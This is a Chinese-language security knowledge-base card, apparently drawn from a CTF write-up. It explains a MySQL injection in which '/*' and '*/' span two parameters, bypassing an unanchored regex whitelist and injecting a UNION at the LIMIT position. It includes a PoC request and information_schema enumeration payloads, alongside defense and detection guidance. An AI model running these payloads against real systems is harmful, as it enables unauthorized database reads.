---
id: web-generic-sqli-prefix-regex-cross-param-comment-union-limit
title: 前缀正则未锚点 + 跨参数 /* */ 注释：price_op 以 < 开头通过白名单、limit 处 */ 收口，注释掉固定 ORDER BY/LIMIT 后在 LIMIT 位 UNION 注入
type: scenario
domain: web
path: web/generic/sqli
technique: cross-param-comment-span-limit-union-injection
tags:
- web
- sqli
- mysql
- comment
- cross-parameter
- regex-bypass
- union
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1038
  verified_at: '2026-12-10T10:34:32+08:00'
  notes: 已对照原文与全部19图核对；re.match未锚点+长度4、price_op=</*>与limit=*/3 union select跨参数注释收口、拼出WHERE price <3 union的推导与图05/09 Burp回显一致；MySQL9.0.1环境（图03）与PROCEDURE ANALYSE失效描述一致
url: /docs/web/generic/sqli/web-generic-sqli-prefix-regex-cross-param-comment-union-limit/
draft: false
kb_aliases:
- 跨参数注释 SQL 注入
- re.match 未锚点绕过
- price_op 注入
- LIMIT 位 union 注入
- Limited 2
- 参数间注释拼接
---

## 一句话结论

Flask 查询接口用 `re.match(r' ?(=|<|<=|<>|>=|>) ?', price_op)` 校验价格操作符（`re.match` 只锚定开头、不要求全串匹配），且 `limit` 参数未校验直接拼接：攻击者提交 `price_op=</*>`（以 `<` 开头、总长 4 通过校验）与 `limit=*/3 UNION SELECT ...`，让 `/*` 与 `*/` 横跨两个参数把原 SQL 中间的 `> <price> ORDER BY 1 LIMIT` 全部注释掉，最终在 LIMIT 位置接上 UNION 完成注入（Limited 2）。

## 原理

- **原 SQL**：`SELECT /*{FLAG1}*/category, name, price, description FROM Menu WHERE price {price_op} {price} ORDER BY 1 LIMIT {limit}`；`price` 被 `float()` 强转、`price_op` 经前缀正则+长度≤4 校验、`limit` 来自请求且**无任何校验**。
- **校验缺陷 1（未锚点）**：`re.match` 只要求字符串开头匹配 ` ?(<|<=|...) ?`，`</*>` 以 `<` 开头即通过；长度 4 不超过限制。校验器把"操作符"当整体检查，但实现是前缀匹配。
- **校验缺陷 2（跨参数注释）**：SQL 拼接后，`price_op` 里的 `/*` 开启块注释，`limit` 里的 `*/` 关闭注释——中间固定拼接的 `> 50.0 ORDER BY 1 LIMIT ` 被整体注释，`limit` 的其余内容成为可直接构造的 SQL。
- **注入形态**：`price=50&price_op=</*>&limit=*/3 UNION SELECT 1,2,3,4` 拼出
  `... WHERE price < /*> 50.0 ORDER BY 1 LIMIT */3 UNION SELECT 1,2,3,4`，
  实际执行 `... WHERE price < 3 UNION SELECT 1,2,3,4`；用子查询替换 UNION 列即可读 `information_schema`/目标表。
- **为什么可行**：MySQL 的 `/* */` 注释可跨任意文本（包括空白与关键字），且 LIMIT 子句在 `ORDER BY` 之后仍可被注释掉；UNION 追加在 LIMIT 之后时，因原 LIMIT 已被注释，语法合法。该手法不依赖多语句、不需要 `;`（代码里还拦截 `;`）。
- **前置**：SELECT 字段数已知（本例 4 列）；MySQL 版本无关（作者注释中的旧版 LIMIT `PROCEDURE ANALYSE` 手法在 8.x 不可用，改用本跨参数注释法）。

## 触发条件

- 用户输入被直接拼进 SQL 且至少两个参数参与拼接；其中被强校验的参数存在"前缀匹配/未锚点/长度限制"类缺陷，另一个参数完全未校验（如 LIMIT）。
- 原 SQL 在可注入位置之前有固定文本（ORDER BY/LIMIT 等），可被块注释跨参数吞掉；MySQL（或支持 `/* */` 的数据库）。
- UNION 列数与类型需匹配；应用拦截 `;` 等但不拦 `/* */`。
- 仅授权测试/CTF 环境。

## 利用步骤

1. 审计源码：定位 `price_op` 的 `re.match` 校验与 `limit` 的直拼；确认 SQL 模板与列数（SELECT 列表 4 列）。
2. 探测：`price=50&price_op=</*>&limit=*/3` 使原 `ORDER BY 1 LIMIT` 被注释，返回正常结果即拼接生效。
3. 构造 UNION：`limit=*/3 UNION SELECT 1,2,3,4`（或 `*/0 UNION SELECT ...`）验证列数；再以子查询替换列：
   `... UNION SELECT 1,(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema='ctf'),3,4`
4. 依次枚举库/表/列并读取目标表（原文最终读 `Flag_XXXX` 表）；若 HTTP/2 或客户端问题导致 400，改用网页传参/hackbar 或换用 GET 参数编码。

## PoC

```http
GET /query?price=50&price_op=</*>&limit=*/3+union+select+1,2,3,4 HTTP/1.1
Host: target

# 拼出的 SQL：
# SELECT /*flag*/category,name,price,description FROM Menu
#   WHERE price < /*> 50.0 ORDER BY 1 LIMIT */3 union select 1,2,3,4
# 实际执行：SELECT ... WHERE price < 3 union select 1,2,3,4
```

```sql
-- 子查询枚举（替换任意一列）
select/**/group_concat(schema_name)from/**/information_schema.schemata
select/**/group_concat(table_name)from/**/information_schema.tables/**/where/**/table_schema='ctf'
select/**/group_concat(column_name)from/**/information_schema.columns/**/where/**/table_name='Flag_xxxx'
select/**/group_concat(value)from/**/Flag_xxxx
```

## 变体与关联

- 与 [[web-generic-sqli-php-multi-param-concat-backslash-cross-boundary]] 对比：相同点为把 `/*` 与 `*/` 分别放在两个参数里跨参数注释、绕过只检查单个参数的过滤；差异点为本卡前一个参数是"前缀正则白名单"而非黑名单，且利用目标是注释掉固定 ORDER BY/LIMIT 后在 LIMIT 位 UNION，无需反斜杠转义/时间盲注，属不同缺陷组合。
- 与 [[web-generic-sqli-mysql-limit-procedure-analyse]]（LIMIT 位 PROCEDURE ANALYSE）对比：本卡针对 MySQL 8.x 中该手法失效后的替代 —— 用跨参数注释把 LIMIT 变成普通 UNION 注入点。
- 变体：前缀校验的其他写法（`startswith`、`in`、`re.search` 未锚定）；用 `#`、`-- `、`/*! */` 替代块注释；把注释开闭拆到更多参数。
- 代码审计要点：校验必须 `fullmatch`/正则加 `^...$`，LIMIT/ORDER BY 等位置参数必须类型化（int）。

## 检测与防御

- 代码：全部 SQL 参数化（预处理语句）；`price_op` 用枚举映射（`<`→`<` 等）而不是正则；`limit` 强转 `int` 并限制范围；校验使用全串匹配。
- 检测：WAF/日志中查询串出现 `/*`+`*/` 跨参数（如 `price_op` 含 `/*`、`limit` 含 `*/`）、操作符参数含非常规字符、LIMIT 参数含 SQL 关键字；应用侧异常 SQL 报错回显。
- 加固：最小数据库权限（只读账号）、关闭详细 SQL 报错；对关键查询做白名单参数与类型校验。
